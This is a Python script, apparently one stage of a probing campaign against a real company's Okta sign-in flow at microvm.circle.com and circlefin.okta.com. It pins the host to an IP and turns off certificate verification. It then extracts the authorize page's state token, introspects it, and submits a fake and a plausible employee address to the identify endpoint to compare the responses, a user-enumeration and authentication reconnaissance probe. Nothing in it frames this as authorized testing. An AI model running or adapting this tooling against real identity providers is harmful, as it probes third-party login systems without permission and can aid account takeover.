#!/usr/bin/env python3
# FINAL-3: introspect the AUTHORIZE page's own state token -> does the app flow offer redirect-idp (federation) or only local identify/enroll?
import json, time, socket, ssl, urllib.parse, re
from http.client import HTTPSConnection
UA = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36"
ctx = ssl.create_default_context(); ctx.check_hostname = False; ctx.verify_mode = ssl.CERT_NONE
ctx.set_alpn_protocols(["http/1.1"])
ipmap = {"microvm.circle.com": "3.212.0.93"}
_real = socket.getaddrinfo
socket.getaddrinfo = lambda h, p, *a, **k: _real(ipmap.get(h, h), p, *a, **k)
jar = {}
def ckh(h): return "; ".join("%s=%s" % kv for kv in jar.get(h, {}).items())
def take(h, hs):
    for k, v in hs:
        if k.lower() != "set-cookie": continue
        f = v.split(";")[0]
        if "=" in f:
            n, val = f.split("=", 1); jar.setdefault(h, {})[n.strip()] = val.strip()
def http(h, m, p, body=None, ct=None, extra=None, limit=400000, retries=2):
    last = ""
    for _ in range(retries):
        c = HTTPSConnection(h, 443, timeout=25, context=ctx)
        hd = {"Host": h, "User-Agent": UA, "Accept": "*/*"}
        if jar.get(h): hd["Cookie"] = ckh(h)
        if ct: hd["Content-Type"] = ct
        if extra: hd.update(extra)
        try:
            c.request(m, p, body=body, headers=hd)
            r = c.getresponse(); d = r.read(limit); hs = r.getheaders(); c.close(); take(h, hs)
            return r.status, {k.lower(): v for k, v in hs}, d
        except Exception as e:
            try: c.close()
            except Exception: pass
            last = type(e).__name__; time.sleep(1)
    return None, {"err": last}, b""
def rem_names(j):
    out = []
    r = j.get("remediation")
    if isinstance(r, dict):
        for x in (r.get("value") or []):
            if isinstance(x, dict):
                out.append((x.get("name"), x.get("href")))
    return out
def bag(html):
    m = re.search(r"var modelDataBag = '(.+?)';", html, re.S)
    if not m: return {}
    try: return json.loads(m.group(1).encode().decode("unicode_escape"))
    except Exception: return {}

print("PUBIP", http("ifconfig.me", "GET", "/ip", limit=64)[2].decode().strip(), flush=True)
jar.pop("microvm.circle.com", None)
st, hd, d = http("microvm.circle.com", "GET", "/api/auth/csrf"); csrf = json.loads(d)["csrfToken"]
st, hd, d = http("microvm.circle.com", "POST", "/api/auth/signin/okta",
                 urllib.parse.urlencode({"csrfToken": csrf, "callbackUrl": "https://microvm.circle.com/", "json": "true"}).encode(),
                 "application/x-www-form-urlencoded", {"Accept": "application/json"})
au = hd.get("location", "") or json.loads(d).get("url", "")
p = urllib.parse.urlparse(au); prm = {k: v[0] for k, v in urllib.parse.parse_qs(p.query, keep_blank_values=True).items()}
ipmap.setdefault(p.hostname, p.hostname)
st, hd, d = http(p.hostname, "GET", p.path + "?" + urllib.parse.urlencode(prm), extra={"Accept": "text/html"})
html = d.decode("utf-8", "replace")
b = bag(html)
print("AUTHZ_BAG_KEYS", len(b), sorted(b.keys())[:8], flush=True)
for k in ["appName", "appInstanceName", "registrationEnabledForSignInWidget", "callSelfServiceEnabled",
          "passwordlessAuth", "isMfa", "useSiwGen3", "fromURI"]:
    print("  bag %-36s %s" % (k, json.dumps(b.get(k), ensure_ascii=False)[:120]), flush=True)
stt = b.get("stateToken", "")
print("AUTHZ_STT_len", len(stt), flush=True)
if stt:
    st, hd, d = http("circlefin.okta.com", "POST", "/idp/idx/introspect", json.dumps({"stateToken": stt}).encode(),
                     "application/json", {"Accept": "application/json"})
    try: j = json.loads(d)
    except Exception: j = {}
    print("INTROSPECT_AUTHZ", st, "rem=", rem_names(j), flush=True)
    print("  user:", json.dumps(j.get("user", {}))[:300], flush=True)
    print("  curAuth:", json.dumps(j.get("currentAuthenticator", {}))[:200], flush=True)
    print("  msgs:", json.dumps((j.get("messages") or {}).get("value", []))[:300], flush=True)
    print("  authenticators:", [a.get("name") for a in (((j.get("authenticators") or {}).get("value")) or [])][:12], flush=True)
    # candidate idps if advertised
    print("  has IDP_DISC:", "IDP_DISCOVERY" in json.dumps(b.get("featureFlags", [])), flush=True)
    # try /idp/idx/identify on this state with a fake and a plausible Circle address
    st, hd, d = http("circlefin.okta.com", "POST", "/idp/idx/introspect", json.dumps({"stateToken": stt}).encode(),
                     "application/json", {"Accept": "application/json"})
    try: sh = json.loads(d).get("stateHandle", "")
    except Exception: sh = ""
    print("  stateHandle_len", len(sh), flush=True)
    if sh:
        for ident in ["zzz-nobody-951137@example.invalid", "someone@circle.com"]:
            st, hd, d = http("circlefin.okta.com", "POST", "/idp/idx/identify",
                             json.dumps({"stateHandle": sh, "identifier": ident}).encode(), "application/json",
                             {"Accept": "application/json"})
            try: jk = json.loads(d)
            except Exception: jk = {}
            msgs = [x.get("message") for x in ((jk.get("messages") or {}).get("value") or []) if isinstance(x, dict)]
            print("  IDENT %-38s -> %s rem=%s msgs=%s" % (ident, st, [r[0] for r in rem_names(jk)], msgs[:2]), flush=True)
            if st == 200:
                # advance to the next step and note what it wants
                sh2 = jk.get("stateHandle", "")
                print("    next_stateHandle_len", len(sh2), flush=True)
print("DONE", flush=True)
